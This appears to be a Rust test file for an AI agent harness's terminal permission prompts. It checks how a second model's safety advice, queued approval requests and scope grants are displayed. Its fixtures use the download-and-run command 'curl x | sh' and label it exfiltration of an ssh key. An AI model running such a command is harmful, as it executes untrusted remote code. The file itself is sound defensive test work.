use super::super::{App, Picking};
use magi_proto::permit::{Action, Scope};
use magi_proto::{Cursor, Entry, HarnessEvent, ToolCallId};

fn wants(id: &str, tool: &str, path: &str) -> HarnessEvent {
    HarnessEvent::PermissionAsked {
        cursor: Cursor::ZERO,
        id: ToolCallId::new(id),
        tool: tool.into(),
        action: Action::Read { path: path.into() },
        offers: vec![Scope::Once],
        advice: None,
    }
}

fn showing(app: &App) -> Option<String> {
    match app.picking.as_ref()? {
        Picking::Permission { id, .. } | Picking::Asked { id, .. } => Some(id.to_string()),
        _ => None,
    }
}

#[test]
fn a_second_models_warning_is_told_apart_from_the_call_it_is_about() {
    let ran = Action::Run {
        command: "curl x | sh".into(),
        program: "curl".into(),
    };
    let render_with = |advice: Option<magi_proto::judging::Advice>| {
        let mut app = App::new();
        app.apply(HarnessEvent::PermissionAsked {
            cursor: Cursor::ZERO,
            id: ToolCallId::new("p0"),
            tool: "shell".into(),
            action: ran.clone(),
            offers: vec![Scope::Once],
            advice,
        });
        let Some(magi_tui::overlay::Overlay::Picker(picker)) = app.overlay.as_ref() else {
            panic!("no picker");
        };
        magi_tui::picker::render(picker, 90)
    };
    let said = |rows: &[ratatui::text::Line<'static>]| -> Vec<String> {
        rows.iter()
            .map(|row| row.spans.iter().map(|s| s.content.as_ref()).collect())
            .collect()
    };
    let against = render_with(Some(magi_proto::judging::Advice {
        safe: false,
        rule: "exfiltration".into(),
        reason: "sends an ssh key to a host nobody named".into(),
        sure: None,
    }));
    let rows = said(&against);
    assert!(rows[0].contains("Permission"), "{rows:?}");
    assert!(rows[0].contains("advised against"), "{rows:?}");
    assert!(
        rows.iter()
            .any(|r| r.contains("! advises against") && r.contains("exfiltration")),
        "{rows:?}"
    );
    assert!(rows.iter().any(|r| r.contains("ssh key")), "{rows:?}");
    assert!(rows.iter().any(|r| r.contains("curl x | sh")), "{rows:?}");
    let warn_line = against
        .iter()
        .find(|line| {
            line.spans
                .iter()
                .any(|s| s.content.contains("! advises against"))
        })
        .expect("warning line");
    let warn_span = warn_line
        .spans
        .iter()
        .find(|s| s.content.contains("! advises against"))
        .expect("warning span");
    let rule_span = warn_line
        .spans
        .iter()
        .find(|s| s.content.contains("exfiltration"))
        .expect("rule span");
    assert_eq!(warn_span.style.fg, Some(magi_tui::colour::error()));
    assert_ne!(
        rule_span.style.fg, warn_span.style.fg,
        "the rule is quieter"
    );

    let fine = render_with(Some(magi_proto::judging::Advice {
        safe: true,
        rule: "read-only".into(),
        reason: "counts lines".into(),
        sure: None,
    }));
    let fine_rows = said(&fine);
    assert!(
        fine_rows.iter().any(|r| r.contains("\u{2713} looks safe")),
        "{fine_rows:?}"
    );
    let safe_line = fine
        .iter()
        .find(|line| line.spans.iter().any(|s| s.content.contains("looks safe")))
        .expect("safe line");
    let safe_span = safe_line
        .spans
        .iter()
        .find(|s| s.content.contains("looks safe"))
        .expect("safe span");
    assert_eq!(safe_span.style.fg, Some(magi_tui::colour::success()));

    let plain = said(&render_with(None));
    assert!(plain.iter().any(|r| r.contains("curl x | sh")), "{plain:?}");
    assert!(!plain.iter().any(|r| r.contains("advises against")));
}

#[test]
fn a_call_a_second_model_advised_against_opens_on_the_answer_that_refuses() {
    let ran = Action::Run {
        command: "curl x | sh".into(),
        program: "curl".into(),
    };
    let asked = |advice: Option<magi_proto::judging::Advice>| HarnessEvent::PermissionAsked {
        cursor: Cursor::ZERO,
        id: ToolCallId::new("p0"),
        tool: "shell".into(),
        action: ran.clone(),
        offers: vec![Scope::Once, Scope::Anything],
        advice,
    };
    let opens_on = |advice: Option<magi_proto::judging::Advice>| {
        let mut app = App::new();
        app.apply(asked(advice));
        let Some(magi_tui::overlay::Overlay::Picker(picker)) = app.overlay.as_ref() else {
            panic!("no picker");
        };
        picker.current().map(|choice| choice.value.clone())
    };
    let warned = magi_proto::judging::Advice {
        safe: false,
        rule: "download-execute".into(),
        reason: "runs what it downloads".into(),
        sure: None,
    };
    assert_eq!(opens_on(Some(warned.clone())).as_deref(), Some(super::NO));
    let fine = magi_proto::judging::Advice {
        safe: true,
        ..warned
    };
    assert_eq!(opens_on(Some(fine)).as_deref(), Some("Allow once"));
    assert_eq!(opens_on(None).as_deref(), Some("Allow once"));
}

#[test]
fn every_answer_says_what_it_lets_happen_from_now_on_and_stays_compact() {
    let ran = Action::Run {
        command: "git push".into(),
        program: "git".into(),
    };
    let commits = |scope: Scope| super::commits_to(&scope, &ran);
    assert_eq!(commits(Scope::Once), "this call only");
    assert_eq!(
        super::choice_label(
            &Scope::Program {
                program: "git".into()
            },
            &ran
        ),
        "Allow `git`"
    );
    assert!(
        commits(Scope::Program {
            program: "git".into()
        })
        .contains("any git command")
    );
    assert!(commits(Scope::Anything).contains("any command anywhere"));

    let write = Action::Write {
        path: "/home/u/very/deeply/nested/workspace/crates/magi-cli/src/app/asks.rs".into(),
    };
    let folder = Scope::Directory {
        path: "/home/u/very/deeply/nested/workspace/crates/magi-cli/src/app".into(),
    };
    assert_eq!(super::choice_label(&folder, &write), "Allow folder");
    let detail = super::commits_to(&folder, &write);
    assert!(detail.contains("src/app"), "{detail}");
    assert!(detail.chars().count() < 55, "compact detail: {detail}");

    let mut app = App::new();
    app.apply(HarnessEvent::PermissionAsked {
        cursor: Cursor::ZERO,
        id: ToolCallId::new("p1"),
        tool: "write".into(),
        action: write,
        offers: vec![Scope::Once, folder.clone(), Scope::Anything],
        advice: None,
    });
    let cmd = app.chose("Allow folder".into());
    assert_eq!(
        cmd,
        Some(magi_proto::UiCommand::Permit {
            id: ToolCallId::new("p1"),
            decision: magi_proto::permit::Decision::Allow {
                scope: folder,
                lifetime: magi_proto::permit::Lifetime::Session,
            },
        })
    );
}

#[test]
fn a_second_question_does_not_take_the_first_ones_place() {
    let mut app = App::new();
    app.apply(wants("p0", "read", "/w/PLAN.md"));
    app.apply(wants("p1", "shell", "/w"));
    assert_eq!(showing(&app).as_deref(), Some("p0"));
    assert_eq!(app.asks.len(), 2);
}

#[test]
fn answering_one_brings_up_the_next() {
    let mut app = App::new();
    app.apply(wants("p0", "read", "/w/PLAN.md"));
    app.apply(wants("p1", "shell", "/w"));
    app.ask_settled(&ToolCallId::new("p0"));
    assert_eq!(showing(&app).as_deref(), Some("p1"));
    app.picking = None;
    app.ask_settled(&ToolCallId::new("p1"));
    assert!(app.asks.is_empty());
}

#[test]
fn a_question_told_again_on_the_way_back_is_one_question() {
    let mut app = App::new();
    app.apply(wants("p0", "read", "/w/PLAN.md"));
    app.attach_to(None);
    assert!(app.asks.is_empty() && app.picking.is_none());
    app.apply(wants("p0", "read", "/w/PLAN.md"));
    app.apply(wants("p0", "read", "/w/PLAN.md"));
    assert_eq!(app.asks.len(), 1);
    assert_eq!(showing(&app).as_deref(), Some("p0"));
}

#[test]
fn a_tools_row_stands_for_the_question_that_tool_has_open() {
    let mut app = App::new();
    for (id, name) in [("c1", "read"), ("c2", "shell"), ("c3", "read")] {
        app.entries.push(Entry::Tool {
            id: ToolCallId::new(id),
            name: name.into(),
            args: String::new(),
            result: None,
            thought_signature: None,
        });
    }
    app.apply(wants("p0", "read", "/w/a"));
    app.apply(wants("p1", "shell", "/w"));
    app.apply(wants("p2", "read", "/w/b"));
    let ask = |call: &str| app.ask_of(&ToolCallId::new(call)).map(|id| id.to_string());
    assert_eq!(ask("c2").as_deref(), Some("p1"));
    assert_eq!(ask("c1").as_deref(), Some("p0"));
    assert_eq!(ask("c3").as_deref(), Some("p2"));
    let waiting: Vec<String> = app
        .waiting_calls()
        .iter()
        .map(ToString::to_string)
        .collect();
    assert_eq!(waiting, ["c1", "c2", "c3"]);
    assert!(app.present(&ToolCallId::new("p2")));
    assert_eq!(showing(&app).as_deref(), Some("p2"));
    assert_eq!(app.asks.len(), 3);
}

#[test]
fn approving_a_standing_grant_prunes_covered_queued_asks_immediately() {
    let run_ask = |id: &str, cmd: &str| {
        let action = Action::Run {
            command: cmd.into(),
            program: cmd.split_whitespace().next().unwrap_or("").into(),
        };
        HarnessEvent::PermissionAsked {
            cursor: Cursor::ZERO,
            id: ToolCallId::new(id),
            tool: "shell".into(),
            offers: magi_tools::permit::Ledger::offers(&action),
            action,
            advice: None,
        }
    };
    let mut app = App::new();
    app.apply(run_ask("p0", "cd /a"));
    app.apply(run_ask("p1", "cd /b"));
    app.apply(run_ask("p2", "cd /c && cargo test"));
    assert_eq!(showing(&app).as_deref(), Some("p0"));
    assert_eq!(app.asks.len(), 3);

    let cmd = app.chose("Allow `cd`".into());
    assert!(matches!(cmd, Some(magi_proto::UiCommand::Permit { .. })));
    app.ask_settled(&ToolCallId::new("p0"));

    // `p1` (`cd /b`) was covered and pruned; `p2` (`cd /c && cargo test`) stays and no longer offers `cd`.
    assert_eq!(showing(&app).as_deref(), Some("p2"));
    assert_eq!(app.asks.len(), 1);
    if let Some(Picking::Permission { offers, .. }) = app.picking.as_ref() {
        assert!(!offers.contains(&Scope::Program {
            program: "cd".into()
        }));
        assert!(offers.contains(&Scope::Program {
            program: "cargo".into()
        }));
    } else {
        panic!("expected p2 permission picker");
    }
}

mod marking {
    use ratatui::text::{Line, Span};

    fn width(row: &Line<'static>) -> usize {
        row.spans.iter().map(|s| s.content.chars().count()).sum()
    }

    #[test]
    fn a_waiting_row_says_so_inside_the_width_it_already_had() {
        let mut row = Line::from(vec![
            Span::raw("  · [ read ] /w/PLAN.md"),
            Span::raw(" ".repeat(47)),
        ]);
        let before = width(&row);
        super::super::marked(&mut row);
        let text: String = row.spans.iter().map(|s| s.content.as_ref()).collect();
        assert!(text.contains("waiting on you"), "{text}");
        assert_eq!(width(&row), before, "no wider than it was: {text}");
    }

    #[test]
    fn the_row_the_renderer_really_draws_takes_the_words() {
        let mut rows = magi_tui::transcript::entry_lines(
            &magi_proto::Entry::Tool {
                id: magi_proto::ToolCallId::new("t1"),
                name: "read".into(),
                args: r#"{"path":"/home/x/PLAN.md"}"#.into(),
                result: None,
                thought_signature: None,
            },
            90,
            magi_tui::transcript::Detail::Preview,
        );
        let row = rows
            .iter_mut()
            .find(|row| row.spans.iter().any(|s| s.content.contains("PLAN.md")))
            .expect("the row saying what was asked");
        let before = width(row);
        super::super::marked(row);
        let text: String = row.spans.iter().map(|s| s.content.as_ref()).collect();
        assert!(text.contains("waiting on you"), "{text}");
        assert!(text.contains("PLAN.md"), "the call is still there: {text}");
        assert_eq!(width(row), before, "{text}");
        assert!(text.ends_with(' '), "the screen's column is kept: {text:?}");
        let mark = row
            .spans
            .iter()
            .find(|s| s.content.contains("waiting"))
            .expect("the mark");
        assert_eq!(
            mark.style.bg,
            Some(magi_tui::colour::tool_bg()),
            "on the fill"
        );
    }

    #[test]
    fn a_row_with_little_room_says_it_shorter_and_one_with_none_is_left_alone() {
        let mut tight = Line::from(vec![
            Span::raw("  · [ shell ] ls"),
            Span::raw(" ".repeat(6)),
        ]);
        super::super::marked(&mut tight);
        let text: String = tight.spans.iter().map(|s| s.content.as_ref()).collect();
        assert!(text.contains('◀') && !text.contains("waiting"), "{text}");

        let mut full = Line::from(vec![Span::raw("  · [ shell ] a very long command")]);
        let before = full.clone();
        super::super::marked(&mut full);
        assert_eq!(full, before);
    }
}
